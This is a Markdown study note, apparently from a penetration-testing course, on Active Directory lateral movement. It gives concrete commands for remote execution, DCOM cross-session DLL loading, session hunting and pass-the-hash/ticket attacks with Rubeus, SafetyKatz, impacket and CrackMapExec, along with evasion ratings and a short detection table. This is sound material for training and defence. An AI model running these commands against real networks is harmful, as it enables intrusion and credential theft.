# 🔀 Active Directory – Lateral Movement

> 📝 Notes on Lateral Movement in Active Directory: how to hop from machine to machine and reuse credentials (PtH / OPtH / PtT) until you reach Domain Admin. Every technique comes with an explanation, the commands, the tools (GitHub badge) and an OPSEC rating.
> 🔗 **Extracting the credentials themselves** (LSASS, SAM/LSA Secrets, Credential Guard, DCSync/NTDS.dit) now has its own note: [AD-Credential-Dumping](AD-Credential-Dumping.md).
> ⚠️ For use in labs and authorized tests only.
> 💡 Diagrams written in `mermaid`: in Notion, click the block and choose **Preview**.

## 🔑 OPSEC key

| Symbol | Meaning |
|---|---|
| 🟢 | Quiet: hard to detect |
| 🟡 | Medium: may get logged |
| 🔴 | Loud: easily detected (MDI / EDR / SIEM) |

---

# 🧭 0. The idea: the Lateral Movement cycle

```mermaid
flowchart LR
    A[Machine you are on] --> H[Hunting<br/>Where are the admins logged on?<br/>Where am I admin?]
    H --> M[Move<br/>PSRemoting / winrs / WMI]
    M --> E[Extract<br/>LSASS / SAM / LSA Secrets / DPAPI / Tickets]
    E --> R[Reuse<br/>PtH / OverPass-the-Hash / PtT]
    R --> A
    R --> DA[Domain Admin → DCSync]
```

📌 **The idea:** Lateral Movement is a repeating loop: find a machine holding stronger credentials than yours → get onto it → extract the credentials → use them to get onto the next machine. Your privileges grow with every lap until you reach DA.

## Credential types in AD

| Type | Example | How it is used |
|---|---|---|
| **Plaintext Password** | `P@ssw0rd` | Anything (RunAs, winrs `-p`, `-Credential`) |
| **NTLM Hash** | `b38ff502...` | **Pass-the-Hash** (NTLM) or **OverPass-the-Hash** (Kerberos with RC4) |
| **Kerberos Keys** | `aes256_hmac 6366...` | **OverPass-the-Hash** with AES (the quietest) |
| **Kerberos Tickets** | TGT / TGS (`.kirbi`) | **Pass-the-Ticket** |
| **Certificates** | `.pfx` | **PKINIT** → TGT (+ UnPAC-the-hash) |

---

# 1️⃣ PowerShell Remoting (WinRM)

## The idea

- **PSRemoting** = "psexec on steroids", only quieter and faster. It uses **WinRM** (Microsoft's implementation of WS-Management).
- Enabled by default since **Server 2012**, with a firewall exception. Ports: **5985 (HTTP)** and **5986 (HTTPS)**.
- The process on the remote machine runs at **high integrity** → you get an **elevated shell** straight away (if you are admin).
- You need to be **local admin** on the machine (or a member of Remote Management Users).

![PowerShell Remoting – the different methods](../images/diag-psremoting.png)
*Needs local admin (or Remote Management Users) → Kerberos for `HTTP/target` → `wsmprovhost.exe` on the target (high integrity). **One-to-One** (`Enter-PSSession`, and `New-PSSession` for stateful), **One-to-Many** (`Invoke-Command` in parallel), or **winrs** over the same service without PowerShell.*

## One-to-One (interactive)

```powershell
Enter-PSSession -ComputerName dcorp-adminsrv.dollarcorp.moneycorp.local      # interactive shell
$sess = New-PSSession -ComputerName dcorp-adminsrv                              # saved session (stateful)
Enter-PSSession -Session $sess
```

📌 **Explanation:** A PSSession is **interactive**, runs in a new process called **`wsmprovhost.exe`** on the remote machine, and is **stateful** (variables persist between commands).

## One-to-Many (Fan-out) — Invoke-Command

```powershell
# command / scriptblock on many machines in parallel
Invoke-Command -ScriptBlock {Get-Process} -ComputerName (Get-Content C:\AD\Tools\servers.txt)

# a script from a local file
Invoke-Command -FilePath C:\scripts\Get-PassHashes.ps1 -ComputerName (Get-Content servers.txt)

# a function loaded locally → runs on the remote machines
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ComputerName (Get-Content servers.txt)
Invoke-Command -ScriptBlock ${function:Get-PassHashes} -ComputerName (Get-Content servers.txt) -ArgumentList <arg>   # positional args only

# stateful commands with Invoke-Command
$Sess = New-PSSession -ComputerName Server1
Invoke-Command -Session $Sess -ScriptBlock {$Proc = Get-Process}
Invoke-Command -Session $Sess -ScriptBlock {$Proc.Name}
```

📌 **Explanation:** `Invoke-Command` is **not interactive** and runs **in parallel** on all machines. It supports `-Credential` (user/password), disconnected sessions, and background jobs. `${function:Name}` sends the function's own code to the remote machine, so no files need copying.

🕵️ **OPSEC:** 🟡 PSRemoting supports **system-wide transcripts** and **deep Script Block Logging**, so everything you type may be logged on the remote machine. Event **4624** (logon type 3), and **wsmprovhost.exe** as a parent process.

---

# 2️⃣ winrs and WSMan-WinRM (without PowerShell)

[![GitHub](https://img.shields.io/badge/GitHub-bohops%2FWSMan--WinRM-181717?logo=github)](https://github.com/bohops/WSMan-WinRM)

```powershell
winrs -r:dcorp-mgmt cmd                                     # shell with the current session (Kerberos)
winrs -r:dcorp-mgmt cmd /c "set computername && set username"
winrs -remote:server1 -u:server1\administrator -p:<PASSWORD> hostname   # explicit credentials
$null | winrs -r:dcorp-mgmt "<command>"                     # from a reverse shell: $null fixes the output redirection problem

WSMan-WinRM.exe <hostname> "<command>" <domain\username> <password>     # explicit credentials
WSMan-WinRM.exe <hostname> "<command>"                                  # with the current session
```

📌 **Explanation:**
- **winrs** uses the same WinRM port (5985) but **without PowerShell** → no transcripts or Script Block Logging on the remote machine.
- **WSMan-WinRM** uses the **`WSMAN.Automation`** COM object and calls **`Win32_Process.Create`** (WMI) over WinRM → a new process on the remote machine. The course uses a modified version that returns the output and accepts credentials.
- 💡 Use **`set username`** and **`set computername`** instead of `whoami.exe` and `hostname.exe`: environment variables rather than running monitored binaries.

🕵️ **OPSEC:** 🟢 / 🟡 Quieter than PSRemoting in terms of logging, but the course warns that **winrs can be detected by MDI**. The logon itself (4624) is still logged.

## Other ways to execute without WinRM (WMI / DCOM / Services / Scheduled Tasks)

📌 If WinRM is blocked or monitored, there are other remote execution methods (all of them need local admin on the target):

```powershell
# ── WMI (port 135 + dynamic) ──
Invoke-WmiMethod -ComputerName <target> -Class Win32_Process -Name Create -ArgumentList "cmd /c <command>"
wmic /node:<target> /user:<DOMAIN\user> process call create "cmd /c <command>"
impacket-wmiexec <DOMAIN>/<user>@<target>                      # From Linux – interactive shell (quieter, no service)

# ── DCOM (port 135) – execution through COM objects ──
$dcom = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","<target>"))
$dcom.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c <command>","7")
#  Other COM objects that can execute: ShellWindows, ShellBrowserWindow, Excel.Application (DDE)

# ── Services (port 445 – SCM) ──
sc.exe \\<target> create <svcname> binPath= "cmd /c <command>"
sc.exe \\<target> start <svcname>
impacket-psexec / impacket-smbexec <DOMAIN>/<user>@<target>   # From Linux

# ── Scheduled Tasks (port 445/135) ──
schtasks /create /S <target> /TN <name> /TR "<command>" /SC ONCE /ST 00:00 /RU SYSTEM
schtasks /run /S <target> /TN <name>
schtasks /delete /S <target> /TN <name> /F
```

📌 **Explanation:** Roughly from quietest to loudest: **WMI (`wmiexec`)** and **DCOM** (no service is created) → **Scheduled Tasks** → **Services (`psexec`/`sc`)**, which create a new service (Event 7045 = very loud). DCOM is useful because it only uses port 135 and executes under a legitimate process (`mmc.exe` / `explorer.exe`).

🕵️ **OPSEC:** 🔴 `psexec`/`sc create` (service + 7045). 🟡 `schtasks` (4698) and WMI (Event 4688 with parent `WmiPrvSE.exe`). 🟡 DCOM (an unusual child under `mmc.exe`).

---

# 3️⃣ Cross-Session Activation (DCOM in another user's session)

📌 **The idea:** (MSDN calls it *Session-to-Session Activation with a Session Moniker*) it lets you create a **COM object inside another logon session**, not your own. COM classes whose activation mode is **"RunAs Interactive User"** run **with the privileges of the user logged on to the machine**.

![Cross-Session Activation – DCOMRunAs](../images/diag-cross-session.png)
*(1) Admin on the machine: `VERSION.dll` in the Windows Photo Viewer folder → (2) `qwinsta` → the victim's session ID → (3-4) `DCOMRunAs` activates `PhotoAcqHWEventHandler` **inside the victim's session** → (5) `rundll32` loads the DLL → the code runs with the victim's token.*

```powershell
qwinsta /server:<hostname>                                   # sessions on the remote machine + their IDs
DCOMRunAs.exe <session id> 00F2B433-44E4-4D88-B2B0-2698A0A91DBA <hostname>
```

📌 **How it works:** The tool activates the COM class **`PhotoAcqHWEventHandler`** inside the target user's session. That class launches `rundll32.exe`, which loads DLLs including `C:\Program Files\Windows Photo Viewer\VERSION.dll` → if you place a (proxied) DLL there (needs admin on the machine), your code **runs in the user's session** (for example a domain admin connected over RDP) without touching LSASS at all.

🕵️ **OPSEC:** 🟡 Writing a DLL into `Program Files` plus `rundll32` with an unusual parent may be monitored, but you avoid dumping LSASS (the most heavily monitored action).

---

# 4️⃣ Hunting: where are the admins? (before you move)

[![GitHub](https://img.shields.io/badge/GitHub-Leo4j%2FInvoke--SessionHunter-181717?logo=github)](https://github.com/Leo4j/Invoke-SessionHunter)
[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit)

```powershell
. C:\AD\Tools\Invoke-SessionHunter.ps1
Invoke-SessionHunter -NoPortScan -RawResults | select Hostname,UserSession,Access
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access   # quieter

Find-DomainUserLocation          # PowerView: where are Domain Admins members logged on
Find-PSRemotingLocalAdminAccess  # which machines am I admin on
```

📌 **Explanation:** **Invoke-SessionHunter** reads sessions from **Remote Registry** (running by default) and does not need admin on the remote machines. The `Access` column tells you whether you are admin on the machine. Full hunting details are in the **AD-Enumeration-Cheatsheet** note.

🕵️ **OPSEC:** 🔴 across the whole domain (MDI knows it), 🟡 if you give it a machine list with `-Targets`.

---

# 5️⃣ Credential Extraction: separate note

📌 After **Hunting** (section 4️⃣ above), the next step is to **extract the credentials** from the machine you reached (LSASS, SAM/LSA Secrets, Service Tickets, or DCSync/NTDS.dit from the whole DC). Because of their size, those details moved to their own note: **[AD-Credential-Dumping](AD-Credential-Dumping.md)**.

Once you have extracted the credentials, come back here to section **6️⃣** below to reuse them (PtH / OverPass-the-Hash / PtT) and continue the loop.

---

# 6️⃣ Reusing credentials: PtH / OverPass-the-Hash / PtT

```mermaid
flowchart TD
    H[NTLM hash] -->|direct NTLM auth| PTH[Pass-the-Hash<br/>sekurlsa::pth – local accounts / DSRM]
    H -->|AS-REQ with RC4| OPTH[OverPass-the-Hash<br/>TGT Kerberos]
    K[AES256 key] -->|AS-REQ with AES – quietest| OPTH
    OPTH --> TGT[TGT]
    T[Ticket .kirbi / base64] --> PTT[Pass-the-Ticket]
    TGT --> ACC[Access any service as that user]
    PTT --> ACC
```

![What each credential type does](../images/diag-cred-reuse.png)
*Plaintext → anything. NT hash → **PtH** (NTLM) or **OPtH** (TGT with RC4 – loudest). AES256 → **OPtH** with `/opsec` (looks normal). Ticket → **PtT**. Certificate → **PKINIT** → TGT + NT hash.*

## OverPass-the-Hash (OPtH)

```powershell
# mimikatz / SafetyKatz – needs elevation
SafetyKatz.exe "sekurlsa::pth /user:administrator /domain:dollarcorp.moneycorp.local /aes256:<aes256keys> /run:cmd.exe" "exit"

# Rubeus – no elevation needed (puts the ticket in the current session)
Rubeus.exe asktgt /user:administrator /rc4:<ntlmhash> /ptt

# Rubeus – needs elevation (new hidden process – the best option)
Rubeus.exe asktgt /user:administrator /aes256:<aes256keys> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

📌 **Explanation:**
- **OPtH** = using the hash or the AES key to request a **real Kerberos TGT** → from there on it is all ordinary Kerberos.
- `sekurlsa::pth` and `/createnetonly` create a process with **logon type 9** (like `runas /netonly`): the local identity stays the same, but any network connection uses the new credentials.
- `/opsec` makes the AS-REQ look like a normal Windows one (pre-auth with AES as usual). Use **AES256**, not RC4: RC4 in a modern domain is an encryption downgrade that MDI detects.
- `/rc4 ... /ptt` without elevation replaces the tickets in your **current** session (you lose your original ticket until `klist purge` and a fresh logon).

## Pass-the-Hash (NTLM)

```text
SafetyKatz.exe "sekurlsa::pth /domain:dcorp-dc /user:Administrator /ntlm:<hash> /run:cmd.exe" "exit"
```

📌 **When PtH instead of OPtH?** When the account is **local** (such as **DSRM** or a machine's local admin) → no Kerberos → NTLM only. ⚠️ With NTLM use the **IP** + TrustedHosts + `-Authentication NegotiateWithImplicitCredential` (details in the Persistence note – DSRM).

### PtH from Linux (impacket / CrackMapExec)

```bash
# directly with the hash – no plaintext needed (the NT hash goes after the colon)
crackmapexec smb 192.168.1.0/24 -u Administrator -H <ntlmhash>        # spray an entire subnet
impacket-psexec  -hashes :<ntlmhash> Administrator@192.168.1.2        # SYSTEM shell (loud – creates a service)
impacket-wmiexec -hashes :<ntlmhash> Administrator@192.168.1.2        # quieter than psexec (WMI)
```

📌 **Explanation:** The format is `:<ntlmhash>` (the part before the colon = empty LM). `wmiexec` is quieter than `psexec` because it does not create a service on the target. CrackMapExec is handy for finding out which machines in the subnet accept this hash as admin.

🕵️ **OPSEC:** 🔴 `psexec` creates a service (Event 7045) = very loud. 🟡 `wmiexec`.

🕵️ **OPSEC:** 🟡 OPtH with AES + `/opsec` is the quietest. 🔴 RC4 and NTLM PtH are easily detected (MDI: "Suspected over-pass-the-hash attack / encryption downgrade").

---

# 🛡️ Detection and protection

| Technique | Detection | Protection |
|---|---|---|
| **PSRemoting** | Transcripts, Script Block Logging (4104), `wsmprovhost.exe` | JEA, fewer local admins, WinRM only from admin workstations |
| **winrs / WSMan** | 4624 (type 3) + process creation, MDI | Same as above + firewall between machines |
| **OPtH / PtH** | 4768 with RC4, logon type 9, MDI | AES-only, **Protected Users** for admins, disable NTLM |

📌 Detection and protection for **credential extraction itself** (LSASS dump, SAM/LSA Secrets, Service Tickets, DCSync) moved to the [AD-Credential-Dumping](AD-Credential-Dumping.md) note (section 🛡️).

> 💡 **The key principle (from the course):** the easiest detection for all of this = **access from a lower tier to a higher asset** (for example a DA logging on to an ordinary server, or a server account talking to the DC in an odd way). The real protection: **Tiering / Enterprise Access Model** + **Protected Users** + stopping admins from logging on to lower-tier machines.

---

# 📚 References

- [HackTricks – Over Pass the Hash / Pass the Key](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/over-pass-the-hash-pass-the-key.html)
- [HackTricks – Pass the Ticket](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/pass-the-ticket.html)
- [The Hacker Recipes – Pass the Key](https://www.thehacker.recipes/ad/movement/kerberos/ptk)
- [The Hacker Recipes – Pass the Hash](https://www.thehacker.recipes/ad/movement/ntlm/pth)
- [Microsoft – Session-to-Session Activation with a Session Moniker](https://learn.microsoft.com/en-us/windows/win32/termserv/session-to-session-activation-with-a-session-moniker)

